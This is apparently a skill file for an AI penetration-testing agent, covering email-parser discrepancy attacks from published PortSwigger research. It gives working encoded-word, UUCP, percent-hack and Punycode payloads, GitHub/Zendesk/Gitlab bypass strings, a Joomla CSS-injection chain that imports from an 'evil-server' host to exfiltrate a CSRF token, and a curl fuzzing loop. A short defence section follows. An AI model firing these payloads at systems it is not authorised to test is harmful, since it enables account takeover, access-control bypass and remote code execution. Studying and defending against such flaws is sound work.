---
name: email-parser-attacks
description: Invoke this skill when testing email-address parsing/validation logic for domain-based access-control bypass or RCE — exploiting discrepancies between how the app, the mailer, and the SMTP server each parse an address, via UUCP/percent-hack source routing, RFC 2047 encoded-word, PHP chr() Unicode overflow, and Punycode decoding. Based on PortSwigger research ("Splitting the Email Atom" by Gareth Heyes).
trigger: email parser, email splitting, email bypass, encoded word, rfc2047, punycode attack, email domain bypass, email access control bypass, uucp email, email verification bypass, email parser discrepancy, saml email bypass
---

# Email Parser Attack Techniques

## Core Concept

Many web apps extract the domain from an email address and use it to infer the user's organization. App → mailer → SMTP server each parse the email differently. Exploiting parser discrepancies lets an attacker verify an address they don't own, bypass domain-based access controls, or achieve RCE.

**Key insight:** The app may parse `user@good.com` but the mailer actually sends to `user@attacker.com`.

---

## UUCP Protocol Abuse

**Sendmail 8.15.2** supports UUCP syntax using `!` as a domain separator (pre-internet protocol):

```
oastify.com!collab\@example.com
```
Mailer sends to `oastify.com`, not `example.com`.

**Variation using backslash escape:**
```
!#$%&'*+/=?^_`{|}~-collab\@psres.net
```

---

## Source Route / Percent Hack

**Postfix 3.6.4** supports source routing via the `%` percent hack:

```
collab%psres.net(@example.com
foo%psres.net@example.com      → delivers to foo@psres.net
```

The `%` is converted to `@` and mail is relayed to the domain before `%`.

---

## Unicode Overflow

In PHP's `chr()` function, values >255 are reduced via `% 256`. This means Unicode characters whose codepoints are multiples of 256 + 0x40 collapse to `@`:

```javascript
String.fromCodePoint(0x100 + 0x40)   // Ā → @  (code point 0x140)
String.fromCodePoint(0x1000 + 0x40)  // ሀ → @
String.fromCodePoint(0x10000 + 0x40) // 𐁀 → @
// Any multiple: 0x10ffff is max Unicode codepoint
```

**Characters that overflow to `@` (0x40) when passed through PHP chr():**
- `Ġ` (U+0140) → `@`
- `ሀ` (U+1040) → `@`
- Any codepoint where `codepoint % 256 === 0x40`

**Use case:** Bypass single-@ validation when app only allows one `@` in email. Inject a second `@` via Unicode overflow.

---

## Encoded-Word (RFC 2047)

RFC 2047 allows encoding arbitrary characters in email headers using hex (Q-encoding) or base64:

**Syntax:**
```
=?charset?encoding?encoded-data?=
```

**Q-encoding (hex):**
```
=?utf-8?q?=41=42=43?=collab@psres.net  → ABCcollab@psres.net
=?iso-8859-1?q?=61=62=63?=collab@psres.net → abccollab@psres.net
```

**Base64 encoding:**
```
=?utf-8?b?Zm9vYmFy?=@psres.net  → foobar@psres.net
```

**UTF-7 charset:**
```
=?utf-7?q?&AGYAbwBvAGIAYQBy-?=@psres.net  → foobar@psres.net
```

**Combining UTF-7 + Q-encoding:**
```
=?utf-7?q?&=41GYAbwBvAGIAYQBy-?=@psres.net  → foobar@psres.net
```

**Detection probes:**
```
=?iso-8859-1?q?=61=62=63?=collab@psres.net
=?utf-8?q?=61=62=63?=collab@psres.net
```
If SMTP interaction shows `abccollab@psres.net` → target decodes encoded-word.

**ARTEX note**: no Burp Suite/Collaborator is available in this container, and no OOB callback domain is
configured here either (same constraint documented in `api-security`'s Phase 5). Swap `collab@psres.net`
for a domain/mailbox you actually control and can check logs on, and verify in-band wherever possible —
read the target's own SMTP bounce/error response, or watch mail arrive at a real mailbox you own, rather
than depending on a third-party collaborator service that isn't present here.

**Ruby Mail gem (508M+ downloads)** decoded encoded-word. Used by: GitHub, Zendesk, Gitlab, many Rails apps.

---

## Email Splitting Case Studies

### GitHub — IdP Email Verification Bypass

GitHub parses emails with encoded-word. Attack:

```
=?x?q?collab=40psres.net=3e=00?=foo@example.com
```

Breakdown:
- `=40` → `@` (at symbol)
- `=3e` → `>` (terminates RCPT TO command)
- `=00` → null (mailer ignores everything after)
- `foo` → local-part before encoded section (satisfies parser)

SMTP conversation: `RCPT TO:<collab@psres.net>`  
App believes email is `foo@example.com` → attacker verifies `collab@psres.net`

**Used for:** Cloudflare Zero Trust bypass (configured "Emails ending in @github.com")

### Zendesk — Support Centre Domain Restriction Bypass

```
" =?x?q?collab=22=40psres.net=3e=00==3c22 x?= "@example.com
```

Breakdown:
- Leading `"` starts quoted local-part
- `=22` → `"` (double quote ends quoted section)
- `=40` → `@`
- `=3e=00` → `>` + null (terminates SMTP, ignores rest)
- `==3c22` → `<"` (opens new quoted section to avoid exception)

Result: `collab@psres.net` — bypasses support centre domain restriction

### Gitlab Enterprise — Domain Registration Restriction

```
=?x?q?collab=40psres.net_?=bar@example.com
```

- `_` = space in Q-encoding
- Space after domain terminates RCPT TO on Postfix

**Gitlab IdP (Gitlab.com itself):**
```
=?iso-8859-1?q?collab=40psres.net=3e=20?=foo@example.com
```
- `=20` = space (Gitlab required iso-8859-1 charset and space not null)

---

## Punycode Attacks

Punycode encodes non-ASCII characters in DNS (`münchen.com` → `xn--mnchen-3ya.com`).

**Malformed Punycode — generate special characters:**
```
psres.net.com.xn--0049.com.psres.net → psres.net.com.,.com.psres.net  (comma)
foo@xn--0117.example.com → foo@@.example.com                           (at symbol)
```

**Fuzzing pattern (changing one byte shifts all character positions):**
```
x@xn--42   → x@,
x@xn--024  → x@@
x@xn--694  → x@;
x@xn--svg/-9x6 → x@<svg/
x@xn--svg/-f18 → x@<svg/
```

### Joomla — RCE via CSS Injection

Joomla decoded Punycode email before XSS escaping.

**Step 1 — Generate `<style` tag via Punycode:**
```
foo@xn--style-321  →  foo@<style
```
Joomla HTML outputs: `foo@ <style >` (adds space and `>` from surrounding HTML)

**Step 2 — CSS injection via name field:**
```
Register account 1:
  email: x@xn--style-321     (decodes to x@<style)

Register account 2:
  name: x{}@import'https://evil-server/evil.css';
  email: x@psres.net
```

When admin views user list, style injection fires → CSS exfiltrates CSRF token → attacker's account promoted to super admin → modify template → **RCE**.

**Other Punycode XSS vectors:**
```
xn--x-0314.xn--0026.xn--0193.xn--0218 → <x.. .=
xn--x-0314.xn--0026.xn--0193.xn--54_52932 → <x.. .='
```

---

## Methodology / Tooling

### 1. Detect encoded-word support

No Burp Collaborator here — point the probe at a mailbox/domain you control instead, and either read the
raw SMTP conversation directly (e.g. `python3 -c "import smtplib; ..."`, already available in this
container) or check what actually arrived:

```python
probe1 = "=?iso-8859-1?q?=61=62=63?=collab@<YOUR-CONTROLLED-DOMAIN>"
probe2 = "=?utf-8?q?=61=62=63?=collab@<YOUR-CONTROLLED-DOMAIN>"
# If SMTP interaction (or the mail that actually arrives) shows "abccollab@<YOUR-CONTROLLED-DOMAIN>" → vulnerable
```

### 2. Generate encoded-word payloads

Encode `@` as `=40`, `>` as `=3e`, null as `=00`, space as `=20`, `<` as `=3c`, `"` as `=22`:

```python
def q_encode(s):
    return ''.join(f'={ord(c):02X}' if not c.isalnum() else c for c in s)

target_email = "victim@corp.com"
payload = f"=?utf-8?q?{q_encode(target_email)}=3e=00?=foo@attacker.com"
```

### 3. Fuzz charset variants (no Burp Intruder/Turbo Intruder in this container)

Drive the same charset fuzzing with a plain bash loop over curl against an HTTP-facing
registration/verification endpoint instead:

```bash
for charset in x utf-8 iso-8859-1 utf-7; do
  for enc in q b; do
    curl -s -X POST https://target/register \
      -d "email==?${charset}?${enc}?...?=foo@attacker.com" \
      -o "resp_${charset}_${enc}.html"
  done
done
```

Charsets worth trying: `x` (unknown — many parsers still decode it), `utf-8`, `iso-8859-1`, `utf-7` (both
`q` and `b` encodings of each).

### 4. Punycode fuzzer

```python
import unicodedata
for i in range(0, 0x10ffff, 1):
    try:
        c = chr(i)
        encoded = c.encode('punycode').decode()
        # Check if encoded form produces special chars
    except: pass
```

---

## Defense (Blue Team)

- **Validate email after all decoding** — not before; apply validation to the final parsed string
- **Use the same library for validation and mailing** — parser discrepancies are the root cause
- **Reject encoded-word in email local-part/domain** — RFC 2047 applies to headers, not addresses
- **Normalize before storing** — use a standard email address library (not custom regex)
- **SMTP envelope inspection** — log the actual RCPT TO domain vs. the claimed domain
- **Block non-ASCII in email domains** — unless explicitly needed for internationalized domains

---

## Related Skills

- **[web-pentesting](../web-pentesting/SKILL.md)** — the general web-app testing context this technique fits within (registration/verification/SSO forms)
- **[saml-attacks](../saml-attacks/SKILL.md)** — SAML-specific email/attribute bypass techniques that overlap with these address-parsing discrepancies
- **[payloads-all-the-things](../payloads-all-the-things/SKILL.md)** — broader payload reference with its own dedicated category covering the same research
